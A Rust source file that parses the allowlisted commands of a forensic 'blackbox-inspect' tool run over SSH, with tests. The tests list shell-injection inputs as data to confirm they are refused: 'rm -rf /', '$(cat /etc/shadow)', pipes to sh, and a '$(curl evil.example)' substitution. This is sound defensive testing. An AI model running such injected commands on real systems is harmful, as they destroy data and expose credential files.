//! The `blackbox-inspect` command grammar: what an outside investigator may ask, parsed strictly
//! from sshd's `SSH_ORIGINAL_COMMAND` (or the program's own arguments when root runs it by hand).
//!
//! ```text
//! command      = inspection *( " " argument )          ; one space between words, nothing else
//! inspection   = "report" | "processes" | "process" | "connections" | "listening" | "logins"
//!              | "ssh" | "persistence" | "file-hash" | "recent-files" | "findings" | "journal"
//! process      = "process" " " pid                      ; 1 ..= 4194304
//! file-hash    = "file-hash" " " path                   ; absolute, canonical, no special characters,
//!                                                       ; not under /dev, /proc, /sys or /run
//! recent-files = "recent-files" " " hours               ; 1 ..= 720
//! findings     = "findings" " " hours                   ; 1 ..= 720
//! journal      = "journal" " " unit " " lines           ; unit [A-Za-z0-9:_.@-]{1,128}, lines 1 ..= 200
//! report       = "report" [ " " hours ]                 ; 24 when absent
//! ```
//!
//! Every other input is refused with a sentence that says why (never echoed back whole): a byte
//! outside printable ASCII (NUL, a newline, a tab), shell punctuation in a path (`;`, `$`, `` ` ``,
//! `|`, `&`, quotes, brackets …), a relative part (`.`, `..`, `//`), a leading zero or sign in a
//! number, an argument too many or too few, a command over [`MAX_COMMAND`] bytes. Nothing here
//! reads the system: the readers are the platform's (`platform/linux/inspect`).

use std::fmt;

/// The longest command accepted (a path of up to [`MAX_PATH`] plus its inspection's name).
pub const MAX_COMMAND: usize = 1100;
/// The longest path `file-hash` takes.
pub const MAX_PATH: usize = 1024;
/// The widest window `recent-files`, `findings` and `report` look back over (30 days).
pub const MAX_HOURS: u32 = 720;
/// The window `report` uses when none is given.
pub const DEFAULT_HOURS: u32 = 24;
/// The most journal lines one `journal` asks for.
pub const MAX_JOURNAL_LINES: u32 = 200;
/// The largest pid Linux hands out (`PID_MAX_LIMIT`).
pub const MAX_PID: u32 = 4_194_304;
const MAX_UNIT: usize = 128;

/// Every inspection name, in the order the grammar lists them.
pub const NAMES: &[&str] = &["report", "processes", "process", "connections", "listening", "logins", "ssh", "persistence",
                             "file-hash", "recent-files", "findings", "journal"];

/// One inspection asked, with its arguments already checked.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Inspection {
    Report { hours: u32 },
    Processes,
    Process { pid: u32 },
    Connections,
    Listening,
    Logins,
    Ssh,
    Persistence,
    FileHash { path: String },
    RecentFiles { hours: u32 },
    Findings { hours: u32 },
    Journal { unit: String, lines: u32 },
}

impl Inspection {
    /// The inspection's name, as asked.
    pub fn name(&self) -> &'static str {
        match self {
            Inspection::Report { .. } => "report",
            Inspection::Processes => "processes",
            Inspection::Process { .. } => "process",
            Inspection::Connections => "connections",
            Inspection::Listening => "listening",
            Inspection::Logins => "logins",
            Inspection::Ssh => "ssh",
            Inspection::Persistence => "persistence",
            Inspection::FileHash { .. } => "file-hash",
            Inspection::RecentFiles { .. } => "recent-files",
            Inspection::Findings { .. } => "findings",
            Inspection::Journal { .. } => "journal",
        }
    }

    /// The arguments as they are echoed in the answer (already checked, so safe to show).
    pub fn args(&self) -> Vec<String> {
        match self {
            Inspection::Report { hours } | Inspection::RecentFiles { hours } | Inspection::Findings { hours } => vec![hours.to_string()],
            Inspection::Process { pid } => vec![pid.to_string()],
            Inspection::FileHash { path } => vec![path.clone()],
            Inspection::Journal { unit, lines } => vec![unit.clone(), lines.to_string()],
            _ => vec![],
        }
    }
}

/// Why a command was refused (a sentence for the investigator; never the command itself).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Refusal(pub String);

impl fmt::Display for Refusal {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(&self.0)
    }
}

fn refuse<T>(why: &str) -> Result<T, Refusal> {
    Err(Refusal(why.to_string()))
}

/// A whole number from *word* within `1 ..= most`: digits only, no sign, no leading zero.
fn number(word: &str, most: u32, what: &str) -> Result<u32, Refusal> {
    let digits_only = !word.is_empty() && word.len() <= 10 && word.bytes().all(|b| b.is_ascii_digit()) && !word.starts_with('0');
    match digits_only.then(|| word.parse::<u32>().ok()).flatten() {
        Some(value) if (1..=most).contains(&value) => Ok(value),
        _ => refuse(&format!("{what} must be a whole number from 1 to {most}")),
    }
}

/// A byte a path may hold: letters, digits and `/ . _ - + @ % , : = ~`. WHY so narrow: nothing
/// here passes a path to a shell, but a path that reads like shell code is refused outright, so
/// no later change can turn one into an injection.
fn path_byte(byte: u8) -> bool {
    byte.is_ascii_alphanumeric() || b"/._-+@%,:=~".contains(&byte)
}

/// The trees a path may not be in: devices (opening one can act — a watchdog arms on open and
/// reboots the machine when closed without its magic byte), the kernel's live views and runtime
/// state. None holds a file an investigation needs hashed (review round 3, #13).
pub const REFUSED_TREES: &[&str] = &["/dev", "/proc", "/sys", "/run"];

/// An absolute, canonical path: starts with `/`, no empty, `.` or `..` part, only [`path_byte`]s,
/// and not in one of the [`REFUSED_TREES`]. (Symbolic links are refused when the file is opened:
/// the platform never follows one, and opens nothing but a regular file.)
pub fn path(word: &str) -> Result<String, Refusal> {
    if word.len() > MAX_PATH {
        return refuse(&format!("a path is at most {MAX_PATH} characters"));
    }
    if !word.starts_with('/') {
        return refuse("a path must be absolute (start with /)");
    }
    if !word.bytes().all(path_byte) {
        return refuse("a path may hold only letters, digits and / . _ - + @ % , : = ~");
    }
    if word.len() > 1 && word[1..].split('/').any(|part| part.is_empty() || part == "." || part == "..") {
        return refuse("a path must be canonical: no empty, . or .. part and no trailing /");
    }
    if REFUSED_TREES.iter().any(|tree| word == *tree || word.strip_prefix(tree).is_some_and(|rest| rest.starts_with('/'))) {
        return refuse("devices and the /proc, /sys and /run trees are never opened");
    }
    Ok(word.to_string())
}

/// A systemd unit name: `[A-Za-z0-9:_.@-]`, at most 128, never starting with `-` or `.` (so it
/// can never read as an option to the journal reader).
pub fn unit(word: &str) -> Result<String, Refusal> {
    let shaped = !word.is_empty() && word.len() <= MAX_UNIT && !word.starts_with(['-', '.'])
        && word.bytes().all(|b| b.is_ascii_alphanumeric() || b":_.@-".contains(&b));
    if shaped { Ok(word.to_string()) } else { refuse("a unit is a systemd unit name (letters, digits and : _ . @ -)") }
}

/// The command's words: printable ASCII only, single spaces between words, no leading or
/// trailing space, at most [`MAX_COMMAND`] bytes.
fn words(command: &[u8]) -> Result<Vec<&str>, Refusal> {
    if command.is_empty() {
        return refuse("ask one inspection: report, processes, process <pid>, connections, listening, logins, ssh, persistence, file-hash <path>, recent-files <hours>, findings <hours>, journal <unit> <lines>");
    }
    if command.len() > MAX_COMMAND {
        return refuse(&format!("a command is at most {MAX_COMMAND} bytes"));
    }
    if !command.iter().all(|byte| (0x20..0x7f).contains(byte)) {
        return refuse("a command holds printable ASCII only (no NUL, newline, tab or other control byte)");
    }
    let text = std::str::from_utf8(command).map_err(|_| Refusal("a command holds printable ASCII only".into()))?;
    let words: Vec<&str> = text.split(' ').collect();
    if words.iter().any(|word| word.is_empty()) {
        return refuse("words are separated by exactly one space");
    }
    Ok(words)
}

fn exactly<'a>(args: &[&'a str], count: usize, usage: &str) -> Result<Vec<&'a str>, Refusal> {
    if args.len() == count { Ok(args.to_vec()) } else { refuse(&format!("usage: {usage}")) }
}

/// The inspection *command* asks for, or why it is refused.
pub fn parse(command: &[u8]) -> Result<Inspection, Refusal> {
    let words = words(command)?;
    let (name, args) = (words[0], &words[1..]);
    Ok(match name {
        "report" => match args {
            [] => Inspection::Report { hours: DEFAULT_HOURS },
            [hours] => Inspection::Report { hours: number(hours, MAX_HOURS, "hours")? },
            _ => return refuse("usage: report [<hours>]"),
        },
        "processes" => { exactly(args, 0, "processes")?; Inspection::Processes }
        "process" => Inspection::Process { pid: number(exactly(args, 1, "process <pid>")?[0], MAX_PID, "pid")? },
        "connections" => { exactly(args, 0, "connections")?; Inspection::Connections }
        "listening" => { exactly(args, 0, "listening")?; Inspection::Listening }
        "logins" => { exactly(args, 0, "logins")?; Inspection::Logins }
        "ssh" => { exactly(args, 0, "ssh")?; Inspection::Ssh }
        "persistence" => { exactly(args, 0, "persistence")?; Inspection::Persistence }
        "file-hash" => Inspection::FileHash { path: path(exactly(args, 1, "file-hash <path>")?[0])? },
        "recent-files" => Inspection::RecentFiles { hours: number(exactly(args, 1, "recent-files <hours>")?[0], MAX_HOURS, "hours")? },
        "findings" => Inspection::Findings { hours: number(exactly(args, 1, "findings <hours>")?[0], MAX_HOURS, "hours")? },
        "journal" => {
            let given = exactly(args, 2, "journal <unit> <lines>")?;
            Inspection::Journal { unit: unit(given[0])?, lines: number(given[1], MAX_JOURNAL_LINES, "lines")? }
        }
        _ => return refuse(&format!("not an inspection; one of: {}", NAMES.join(", "))),
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ok(text: &str) -> Inspection {
        parse(text.as_bytes()).unwrap_or_else(|why| panic!("{text:?} refused: {why}"))
    }

    fn refused(bytes: &[u8]) {
        assert!(parse(bytes).is_err(), "{:?} must be refused", String::from_utf8_lossy(bytes));
    }

    #[test]
    fn every_inspection_of_the_allowlist_parses_with_its_bounded_arguments() {
        assert_eq!(ok("report"), Inspection::Report { hours: 24 });
        assert_eq!(ok("report 72"), Inspection::Report { hours: 72 });
        assert_eq!(ok("processes"), Inspection::Processes);
        assert_eq!(ok("process 4194304"), Inspection::Process { pid: MAX_PID });
        assert_eq!(ok("connections"), Inspection::Connections);
        assert_eq!(ok("listening"), Inspection::Listening);
        assert_eq!(ok("logins"), Inspection::Logins);
        assert_eq!(ok("ssh"), Inspection::Ssh);
        assert_eq!(ok("persistence"), Inspection::Persistence);
        assert_eq!(ok("file-hash /usr/bin/ssh"), Inspection::FileHash { path: "/usr/bin/ssh".into() });
        assert_eq!(ok("file-hash /"), Inspection::FileHash { path: "/".into() });
        assert_eq!(ok("recent-files 720"), Inspection::RecentFiles { hours: 720 });
        assert_eq!(ok("findings 1"), Inspection::Findings { hours: 1 });
        assert_eq!(ok("journal ssh.service 200"), Inspection::Journal { unit: "ssh.service".into(), lines: 200 });
        assert_eq!(ok("journal getty@tty1.service 5"), Inspection::Journal { unit: "getty@tty1.service".into(), lines: 5 });
        for name in NAMES {
            assert!(parse(name.as_bytes()).is_ok() || parse(format!("{name} 1").as_bytes()).is_ok()
                    || parse(format!("{name} /x").as_bytes()).is_ok() || parse(format!("{name} x 1").as_bytes()).is_ok(), "{name}");
        }
    }

    #[test]
    fn shell_injection_attempts_are_refused() {
        for attack in ["processes; rm -rf /", "processes;id", "processes && id", "processes | sh", "processes `id`",
                       "process $(id)", "process 1;id", "file-hash /etc/passwd;id", "file-hash $(cat /etc/shadow)",
                       "file-hash /tmp/`id`", "file-hash /tmp/a|b", "file-hash /tmp/a>b", "file-hash /tmp/*",
                       "file-hash '/etc/shadow'", "file-hash \"/etc/shadow\"", "file-hash /tmp/a\\b", "journal ssh;id 5",
                       "journal $(id) 5", "journal --file=/etc/shadow 5", "journal -o 5", "journal .hidden 5", "report $HOME",
                       "sh", "bash -c id", "scp -t /tmp", "internal-sftp", "/usr/lib/openssh/sftp-server", "rsync --server"] {
            refused(attack.as_bytes());
        }
    }

    #[test]
    fn control_bytes_newlines_and_nul_are_refused() {
        refused(b"processes\nid");
        refused(b"processes\r");
        refused(b"processes\0");
        refused(b"file-hash /etc/passwd\0/etc/shadow");
        refused(b"process\t1");
        refused(b"ssh\x1b[2J");
        refused("file-hash /tmp/caf\u{e9}".as_bytes());
        refused(b"\xff\xfe");
        refused(b"");
    }

    /// Review round 3, #13: a device, kernel or runtime file is never opened for an investigator
    /// (a watchdog arms on open and reboots the machine when closed).
    #[test]
    fn device_kernel_and_runtime_trees_are_refused() {
        for path in ["file-hash /dev", "file-hash /dev/watchdog", "file-hash /dev/sda", "file-hash /proc/self/environ",
                     "file-hash /proc", "file-hash /sys/kernel/x", "file-hash /run/utmp", "file-hash /run"] {
            refused(path.as_bytes());
        }
        assert_eq!(ok("file-hash /devices/x"), Inspection::FileHash { path: "/devices/x".into() }, "only the tree itself");
        assert_eq!(ok("file-hash /runner/x"), Inspection::FileHash { path: "/runner/x".into() });
    }

    #[test]
    fn relative_and_traversing_paths_are_refused() {
        for path in ["file-hash ../etc/shadow", "file-hash etc/shadow", "file-hash /etc/../etc/shadow", "file-hash /etc/./shadow",
                     "file-hash /etc//shadow", "file-hash /etc/", "file-hash /..", "file-hash ~/x", "file-hash /a/b/.."] {
            refused(path.as_bytes());
        }
    }

    #[test]
    fn very_long_arguments_and_out_of_range_numbers_are_refused() {
        refused(format!("file-hash /{}", "a".repeat(MAX_PATH)).as_bytes());
        refused(format!("processes {}", "x".repeat(MAX_COMMAND)).as_bytes());
        refused("a".repeat(1 << 20).as_bytes());
        refused(format!("journal {} 5", "u".repeat(MAX_UNIT + 1)).as_bytes());
        for bad in ["process 0", "process 4194305", "process 01", "process +1", "process -1", "process 1e3", "process 99999999999",
                    "recent-files 0", "recent-files 721", "findings 007", "journal ssh 0", "journal ssh 201", "report 0", "report 721"] {
            refused(bad.as_bytes());
        }
    }

    #[test]
    fn spacing_and_argument_counts_are_exact() {
        for bad in [" processes", "processes ", "processes  ", "process  1", "processes extra", "process", "process 1 2",
                    "file-hash", "file-hash /a /b", "journal ssh", "journal ssh 5 6", "report 1 2", "PROCESSES", "Report"] {
            refused(bad.as_bytes());
        }
    }

    #[test]
    fn a_refusal_never_echoes_the_command() {
        let secret = "file-hash /tmp/$(curl evil.example)";
        let why = parse(secret.as_bytes()).unwrap_err().0;
        assert!(!why.contains("evil.example") && !why.contains("curl"), "{why}");
    }

    #[test]
    fn arbitrary_bytes_never_panic_and_only_allowlisted_names_pass() {
        // A small deterministic fuzz: every input is either refused or names an allowlisted inspection.
        let mut seed: u64 = 0x9E37_79B9_7F4A_7C15;
        let alphabet = b"abcdefghijklmnopqrstuvwxyz0123456789 /.-;$`|&()<>'\"\\\n\0\t*?~@:_=+%,";
        for _ in 0..20_000 {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            let len = (seed % 40) as usize;
            let bytes: Vec<u8> = (0..len).map(|i| alphabet[((seed >> (i % 50)) as usize + i * 7) % alphabet.len()]).collect();
            if let Ok(inspection) = parse(&bytes) {
                assert!(NAMES.contains(&inspection.name()));
                assert!(!bytes.iter().any(|b| b"\n\0\t;$`|&()<>'\"\\*?".contains(b)), "{:?}", String::from_utf8_lossy(&bytes));
            }
        }
    }
}
